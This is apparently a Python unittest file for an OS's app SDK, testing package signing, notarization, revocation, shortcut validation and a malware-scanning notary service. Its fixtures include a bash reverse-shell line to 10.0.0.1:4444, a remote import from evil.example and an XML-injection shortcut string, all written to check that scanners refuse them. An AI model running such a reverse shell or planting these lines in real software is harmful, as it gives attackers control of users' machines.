"""The SDK's packages, Doodle Signature (notarization), revocation and App Check; and the notary service.
Needs python3-cryptography. The notary test also needs the antivirus engines ($DOODLE_AVHEUR, $DOODLE_AVSCAN).
Run: python3 -m unittest discover -s os/tests"""
import base64
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import unittest
import urllib.request
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
NOTARY = ROOT / "services" / "notary" / "doodle-notary"   # not in the public source
sys.path.insert(0, str(ROOT / "sdk" / "lib"))
try:
    import cryptography  # noqa: F401
    import doodlepkg as pkg
except ImportError:
    pkg = None


def use_home(home):
    """Points doodlepkg at a throwaway home (its paths are module globals)."""
    home = Path(home)
    pkg.HOME, pkg.DATA, pkg.CONF = home, home / ".local/share/doodle", home / ".config/doodle"
    pkg.USER_APPS, pkg.APP_DATA, pkg.REGISTRY = pkg.DATA / "apps", pkg.DATA / "app-data", pkg.DATA / "apps.json"
    pkg.GRANTS, pkg.DESKTOP_DIR, pkg.MIME_DIR = pkg.CONF / "app-permissions.json", home / ".local/share/applications", home / ".local/share/mime"
    pkg.DEV_KEY_DIR, pkg.APP_CHECK = pkg.CONF / "developer", pkg.CONF / "app-check.json"
    pkg.SYSTEM_APPS = home / "system-apps"
    pkg.TRUSTED_DIRS = [home / "trusted"]


def make_app(root, ident="com.example.Hello", extra=None):
    shutil.copytree(ROOT / "sdk" / "templates" / "basic", root)
    m = json.loads((root / "doodle.json").read_text())
    m["id"] = ident
    (root / "doodle.json").write_text(json.dumps(m))
    for name, body in (extra or {}).items():
        (root / name).write_text(body)
    return root


@unittest.skipUnless(pkg, "needs python3-cryptography")
class PackageTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.t = Path(self.tmp.name)
        use_home(self.t / "home")
        pkg.keygen(pkg.DEV_KEY_DIR)
        # the notary's key, as DoodleOS would ship it
        nk = self.t / "notary"
        pkg.keygen(nk)
        os.replace(nk / "signing-key.pub", nk / "test-1.pub")
        self.notary_key = pkg.load_key(nk / "signing-key.pem")
        pkg.NOTARY_KEY_DIRS = [nk]
        pkg.REVOKED_FILES = [self.t / "revoked.json"]

    def tearDown(self):
        self.tmp.cleanup()

    def packed(self, ident="com.example.Hello"):
        out, _m, _fp = pkg.pack(make_app(self.t / ident, ident), self.t / f"{ident}.doodle")
        return out

    def notarize(self, path):
        p = pkg.Package(path)
        ticket, sig = pkg.make_ticket(p, {"test": True}, self.notary_key, "test-1")
        pkg.staple(path, ticket, sig)
        return ticket, sig

    def test_pack_verify_and_tamper(self):
        f = self.packed()
        p = pkg.Package(f)
        self.assertEqual(p.id, "com.example.Hello")
        self.assertIsNone(p.notary)
        self.assertTrue(p.summary()["needs_approval"])
        bad = self.t / "bad.doodle"
        with zipfile.ZipFile(f) as src, zipfile.ZipFile(bad, "w") as z:
            for zi in src.infolist():
                data = src.read(zi)
                z.writestr(zi, data.replace(b"Hello", b"Hacked") if zi.filename == "app.js" else data)
        with self.assertRaises(pkg.PackageError):
            pkg.Package(bad)

    def test_pack_from_inside_the_folder(self):
        # `doodle-sdk pack` with no folder: the package lands next to the folder, and an older package
        # left inside it is never packed into the new one
        root = make_app(self.t / "hello")
        (root / "old.doodle").write_bytes(b"PK leftover")
        here = os.getcwd()
        os.chdir(root)
        try:
            out, _m, _fp = pkg.pack(".")
        finally:
            os.chdir(here)
        self.assertEqual(out.parent, self.t)
        with zipfile.ZipFile(out) as z:
            self.assertNotIn("old.doodle", z.namelist())
            self.assertIn("app.js", z.namelist())

    def test_doodle_signature(self):
        f = self.packed()
        ticket, sig = self.notarize(f)
        p = pkg.Package(f)                                   # the developer's signature still holds
        self.assertTrue(p.notary)
        self.assertFalse(p.summary()["needs_approval"])
        # a ticket moved onto another app is worthless
        g = self.packed("com.example.Other")
        pkg.staple(g, ticket, sig)
        self.assertIsNone(pkg.Package(g).notary)
        # a forged ticket (not the notary's key) is worthless
        t = json.loads(ticket)
        t["app"] = "com.example.Other"
        forged = json.dumps(t).encode()
        pkg.staple(g, forged, base64.b64encode(pkg.load_key().sign(forged)))
        self.assertIsNone(pkg.Package(g).notary)
        # without the notary's public key on the computer, nothing is trusted
        pkg.NOTARY_KEY_DIRS = [self.t / "nowhere"]
        self.assertIsNone(pkg.Package(f).notary)

    def test_revocation(self):
        f = self.packed()
        self.notarize(f)
        lst = pkg.sign_revocations([{"app": "com.example.Hello", "reason": "steals passwords"}], self.notary_key, "test-1")
        (self.t / "revoked.json").write_text(json.dumps(lst))
        p = pkg.Package(f)
        self.assertEqual(p.revoked, "steals passwords")
        with self.assertRaises(pkg.PackageError):
            pkg.install(p)
        # a list not signed by the notary is ignored
        lst["list"]["revoked"][0]["app"] = "com.example.Other"
        (self.t / "revoked.json").write_text(json.dumps(lst))
        self.assertIsNone(pkg.Package(f).revoked)

    def test_revoked_update_leaves_the_installed_copy(self):
        # a revoked build is refused before anything is unpacked: the good copy already installed stays as it was
        root = make_app(self.t / "hello")
        f1, _m, _fp = pkg.pack(root, self.t / "v1.doodle")
        folder = pkg.install(pkg.Package(f1))
        before = (folder / "app.js").read_bytes()
        (root / "app.js").write_text("// a harmful update\n")
        f2, _m, _fp = pkg.pack(root, self.t / "v2.doodle")
        lst = pkg.sign_revocations([{"contents": pkg.Package(f2).contents_sha, "reason": "harmful build"}], self.notary_key, "test-1")
        (self.t / "revoked.json").write_text(json.dumps(lst))
        update = pkg.Package(f2)
        self.assertEqual(update.revoked, "harmful build")
        with self.assertRaises(pkg.PackageError):
            pkg.install(update)
        self.assertEqual((folder / "app.js").read_bytes(), before)
        self.assertIsNone(pkg.Package(f1).revoked)          # only that build, not the app

    def test_install_refuses_a_changed_file_of_the_same_size(self):
        # same size, different bytes: caught by the SHA-256 while unpacking, and nothing is left behind
        f = self.packed()
        bad = self.t / "same-size.doodle"
        with zipfile.ZipFile(f) as src, zipfile.ZipFile(bad, "w") as z:
            for zi in src.infolist():
                data = src.read(zi)
                if zi.filename == "app.js":
                    data = data[:-2] + (b"!" if data[-2:-1] != b"!" else b"?") + data[-1:]
                z.writestr(zi, data)
        with self.assertRaises(pkg.PackageError):
            pkg.install(pkg.Package(bad))
        self.assertFalse((pkg.USER_APPS / "com.example.Hello").exists())
        self.assertEqual([p for p in pkg.USER_APPS.iterdir()] if pkg.USER_APPS.exists() else [], [])

    def test_shortcut_rules(self):
        good = {"id": "new-note", "keys": "Super+Shift+N", "title": "New note"}
        bad = lambda **kw: pkg.check_shortcuts({"shortcuts": [{**good, **kw}]})
        self.assertEqual(pkg.check_shortcuts({"shortcuts": [good, {"id": "b", "keys": "alt + ctrl + g", "title": "B"}]}), [])
        self.assertEqual(pkg.parse_shortcut("shift+SUPER+n"), "W-S-n")
        for keys, why in (("Super+P", "belongs to DoodleOS (Print)"), ("cmd+space", "belongs to DoodleOS"), ("Alt+F4", "belongs to DoodleOS"),
                          ("Ctrl+Alt+F3", "belongs to DoodleOS"), ("Ctrl+C", "get in the way"), ("N", "get in the way"), ("Shift+F2", "get in the way"),
                          ("Super+Tab", "belongs to DoodleOS (Workspaces)"), ("Super+Super+N", "twice"), ("Super+", "needs a key"), ("Super+Shift", "needs a key"),
                          ("Super+é", "use a letter"), ("Super+N+M", "isn't Super"), ("Super-N", "use a letter"), ("", "must be text"), (5, "must be text"),
                          ('Super+N"/><action name="Exit', "use a letter")):
            e = bad(keys=keys)
            self.assertEqual(len(e), 1, (keys, e))
            self.assertIn(why, e[0], keys)
        for kw in ({"id": "New Note"}, {"id": "../x"}, {"id": None}, {"title": ""}, {"title": "x" * 41}, {"title": "a\nb"}, {"command": "rm"}):
            self.assertTrue(bad(**kw), kw)
        self.assertTrue(pkg.check_shortcuts({"shortcuts": {}}))
        self.assertTrue(pkg.check_shortcuts({"shortcuts": [good, good]}))
        self.assertTrue(pkg.check_shortcuts({"shortcuts": [{"id": f"s{i}", "keys": f"Super+{i}", "title": "x"} for i in range(9)]}))

    def test_the_signer_and_the_installer_refuse_reserved_shortcuts(self):
        app = make_app(self.t / "app")
        m = json.loads((app / "doodle.json").read_text())
        m["shortcuts"] = [{"id": "p", "keys": "Super+P", "title": "Mine"}]
        (app / "doodle.json").write_text(json.dumps(m))
        with self.assertRaisesRegex(pkg.PackageError, "belongs to DoodleOS"):
            pkg.pack(app, self.t / "a.doodle")
        check, pkg.check_shortcuts = pkg.check_shortcuts, lambda _m: []      # somebody signs it with a changed SDK
        try:
            pkg.pack(app, self.t / "a.doodle")
        finally:
            pkg.check_shortcuts = check
        with self.assertRaises(pkg.PackageError):
            pkg.Package(self.t / "a.doodle")

    def test_blocked_code(self):
        for name, body, stops in (("x.js", "import a from 'https://evil.example/a.js';", True), ("x.js", "const m = await import('//cdn.example/m.js')", True),
                                  ("x.js", "// see https://example.com\nimport a from './a.js';", False), ("x.html", '<a href="javascript:go()">x</a>', True),
                                  ("x.html", "<script src='https://cdn.example/x.js'></script>", True), ("x.html", "<script>go()</script>", True)):
            with tempfile.TemporaryDirectory() as d:
                app = make_app(Path(d) / "app", extra={name: body})
                self.assertEqual(bool(pkg.check_app(app)[1]), stops, body)

    def test_app_check(self):
        f = self.packed()
        pkg.install(pkg.Package(f))
        ok, why = pkg.may_open("com.example.Hello")
        self.assertFalse(ok)
        self.assertEqual(why["why"], "unverified")
        listing = pkg.app_check_listing()
        self.assertEqual([b["name"] for b in listing["blocked"]], ["Hello"])
        self.assertTrue(pkg.app_check_allow(why["key"]))       # Settings › Open Anyway
        self.assertEqual(pkg.may_open("com.example.Hello"), (True, None))
        pkg.remove("com.example.Hello")                         # removing forgets the approval
        self.assertFalse(pkg.app_check_allowed(why["key"]))

    def test_notarized_apps_open_straight_away(self):
        f = self.packed()
        self.notarize(f)
        pkg.install(pkg.Package(f))
        self.assertEqual(pkg.may_open("com.example.Hello"), (True, None))
        self.assertEqual(pkg.app_check_listing()["blocked"], [])


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


@unittest.skipUnless(pkg, "needs python3-cryptography")
@unittest.skipUnless(NOTARY.exists(), "the notary's server isn't in the public source")
class NotaryServiceTests(unittest.TestCase):
    """doodle-notary end to end, through doodle-sdk notarize."""

    @classmethod
    def setUpClass(cls):
        heur, scan = os.environ.get("DOODLE_AVHEUR"), os.environ.get("DOODLE_AVSCAN")
        if not (heur and scan and os.access(heur, os.X_OK) and os.access(scan, os.X_OK)):
            raise unittest.SkipTest("set DOODLE_AVHEUR and DOODLE_AVSCAN to the built engines")
        cls.tmp = tempfile.TemporaryDirectory()
        cls.t = Path(cls.tmp.name)
        env = dict(os.environ, NOTARY_KEY=str(cls.t / "nk" / "key.pem"), NOTARY_KEY_ID="test-1", NOTARY_STATE=str(cls.t / "state"),
                   DOODLE_SDK_LIB=str(ROOT / "sdk" / "lib"))
        notary = str(NOTARY)
        subprocess.run([sys.executable, notary, "keygen", str(cls.t / "nk"), "--id", "test-1"], env=env, check=True, capture_output=True)
        cls.port = free_port()
        cls.srv = subprocess.Popen([sys.executable, notary, "serve", "--port", str(cls.port)], env=env, stdout=subprocess.DEVNULL)
        for _ in range(100):
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{cls.port}/health", timeout=1)
                break
            except OSError:
                time.sleep(0.1)
        cls.env = dict(env, DOODLE_HOME=str(cls.t / "home"), HOME=str(cls.t / "home"), DOODLE_NOTARY_KEYS=str(cls.t / "nk"))
        cls.sdk = [sys.executable, str(ROOT / "sdk" / "bin" / "doodle-sdk")]
        subprocess.run(cls.sdk + ["keygen"], env=cls.env, check=True, capture_output=True)

    @classmethod
    def tearDownClass(cls):
        cls.srv.terminate()
        cls.srv.wait(timeout=10)
        cls.tmp.cleanup()

    def sdk_run(self, *args):
        return subprocess.run(self.sdk + list(args), env=self.env, capture_output=True, text=True, timeout=600)

    def test_clean_app_gets_a_signature(self):
        app = make_app(self.t / "clean", "com.example.Clean")
        out = self.t / "clean.doodle"
        self.assertEqual(self.sdk_run("pack", str(app), "-o", str(out)).returncode, 0)
        r = self.sdk_run("notarize", str(out), "--server", f"http://127.0.0.1:{self.port}")
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        self.assertIn("Doodle Signature added", r.stdout)
        self.assertIn("Doodle Signature: yes", self.sdk_run("info", str(out)).stdout)

    def test_malware_is_refused(self):
        app = make_app(self.t / "bad", "com.example.Bad", {"setup.sh": "#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"})
        out = self.t / "bad.doodle"
        self.assertEqual(self.sdk_run("pack", str(app), "-o", str(out)).returncode, 0)
        r = self.sdk_run("notarize", str(out), "--server", f"http://127.0.0.1:{self.port}")
        self.assertEqual(r.returncode, 1)
        self.assertIn("ReverseShell", r.stdout)
        self.assertIn("Doodle Signature: no", self.sdk_run("info", str(out)).stdout)


@unittest.skipUnless(pkg, "needs python3-cryptography")
@unittest.skipUnless(NOTARY.exists(), "the notary's server isn't in the public source")
class NotaryYaraTests(unittest.TestCase):
    """doodle-notary on a small host: DoodleOS's heuristics plus YARA rules instead of ClamAV."""

    @classmethod
    def setUpClass(cls):
        heur = os.environ.get("DOODLE_AVHEUR")
        if not (heur and os.access(heur, os.X_OK)):
            raise unittest.SkipTest("set DOODLE_AVHEUR to the built engine")
        try:
            import yara
        except ImportError:
            raise unittest.SkipTest("needs yara-python")
        cls.tmp = tempfile.TemporaryDirectory()
        cls.t = Path(cls.tmp.name)
        (cls.t / "yara").mkdir()
        yara.compile(source='rule Test_Doodle_Miner { meta: author = "DoodleOS tests" strings: $a = "doodle-test-miner-4f1c" '
                            'condition: $a }').save(str(cls.t / "yara" / "rules.yarc"))
        (cls.t / "yara" / "rules.json").write_text(json.dumps({"package": "Test rules", "created": "2026-12-11", "rules": 1,
            "sources": [{"repository": "tests", "license": "MIT", "rules": 1}]}))
        env = dict(os.environ, NOTARY_KEY=str(cls.t / "nk" / "key.pem"), NOTARY_KEY_ID="test-1", NOTARY_STATE=str(cls.t / "state"),
                   DOODLE_SDK_LIB=str(ROOT / "sdk" / "lib"), NOTARY_ENGINES="heuristics,yara",
                   DOODLE_YARA_RULES=str(cls.t / "yara" / "rules.yarc"), DOODLE_AVSCAN="/nonexistent")
        notary = str(NOTARY)
        subprocess.run([sys.executable, notary, "keygen", str(cls.t / "nk"), "--id", "test-1"], env=env, check=True, capture_output=True)
        cls.port = free_port()
        cls.srv = subprocess.Popen([sys.executable, notary, "serve", "--port", str(cls.port)], env=env, stdout=subprocess.DEVNULL)
        for _ in range(100):
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{cls.port}/health", timeout=1)
                break
            except OSError:
                time.sleep(0.1)
        cls.env = dict(env, DOODLE_HOME=str(cls.t / "home"), HOME=str(cls.t / "home"), DOODLE_NOTARY_KEYS=str(cls.t / "nk"))
        cls.sdk = [sys.executable, str(ROOT / "sdk" / "bin" / "doodle-sdk")]
        subprocess.run(cls.sdk + ["keygen"], env=cls.env, check=True, capture_output=True)

    @classmethod
    def tearDownClass(cls):
        cls.srv.terminate()
        cls.srv.wait(timeout=10)
        cls.tmp.cleanup()

    def pack_and_notarize(self, name, extra=None):
        app = make_app(self.t / name, f"com.example.{name.title()}", extra)
        out = self.t / f"{name}.doodle"
        self.assertEqual(subprocess.run(self.sdk + ["pack", str(app), "-o", str(out)], env=self.env, capture_output=True).returncode, 0)
        r = subprocess.run(self.sdk + ["notarize", str(out), "--server", f"http://127.0.0.1:{self.port}"], env=self.env,
                           capture_output=True, text=True, timeout=600)
        return out, r

    def test_clean_app_gets_a_signature_that_names_yara(self):
        out, r = self.pack_and_notarize("clean")
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        checks = json.loads(zipfile.ZipFile(out).read("META-INF/NOTARY"))["checks"]
        self.assertEqual(checks["yara"], "Test rules 2026-12-11, 1 rules")
        self.assertIn("heuristics", checks)
        self.assertNotIn("clamav", checks)

    def test_a_yara_match_is_refused_and_credits_the_rule(self):
        _out, r = self.pack_and_notarize("miner", {"miner.js": "// doodle-test-miner-4f1c\n"})
        self.assertEqual(r.returncode, 1, r.stderr + r.stdout)
        self.assertIn("YARA: miner.js: Test_Doodle_Miner (rule by DoodleOS tests)", r.stdout)

    def test_a_browser_gets_a_page(self):
        with urllib.request.urlopen(f"http://127.0.0.1:{self.port}/", timeout=5) as r:
            self.assertIn("text/html", r.headers["Content-Type"])
            self.assertIn("The DoodleOS notary", r.read().decode())

    def test_engines_lists_the_rule_sources(self):
        e = json.loads(urllib.request.urlopen(f"http://127.0.0.1:{self.port}/v1/engines", timeout=5).read())
        self.assertEqual(e["engines"], ["heuristics", "yara"])
        self.assertEqual(e["yara"]["sources"][0]["license"], "MIT")

    def test_stopping_finishes_the_app_being_checked(self):
        # a host that redeploys sends SIGTERM: an upload under way still gets its answer, then the server leaves
        notary = str(NOTARY)
        port = free_port()
        srv = subprocess.Popen([sys.executable, notary, "serve", "--port", str(port)], env=self.env, stdout=subprocess.DEVNULL)
        self.addCleanup(srv.kill)
        for _ in range(100):
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{port}/health", timeout=1).close()
                break
            except OSError:
                time.sleep(0.1)
        app = make_app(self.t / "halfway", "com.example.Halfway")
        out = self.t / "halfway.doodle"
        subprocess.run(self.sdk + ["pack", str(app), "-o", str(out)], env=self.env, check=True, capture_output=True)
        data = out.read_bytes()
        with socket.create_connection(("127.0.0.1", port), timeout=60) as c:
            c.sendall(b"POST /v1/notarize HTTP/1.0\r\nContent-Length: %d\r\n\r\n" % len(data) + data[:100])
            time.sleep(0.5)
            srv.terminate()
            time.sleep(1)
            self.assertIsNone(srv.poll(), "it left with an upload under way")
            c.sendall(data[100:])
            answer = b""
            while chunk := c.recv(65536):
                answer += chunk
        self.assertIn(b" 200 ", answer.split(b"\r\n")[0])
        self.assertIn(b'"ticket"', answer)
        self.assertEqual(srv.wait(timeout=10), 0)


if __name__ == "__main__":
    unittest.main()
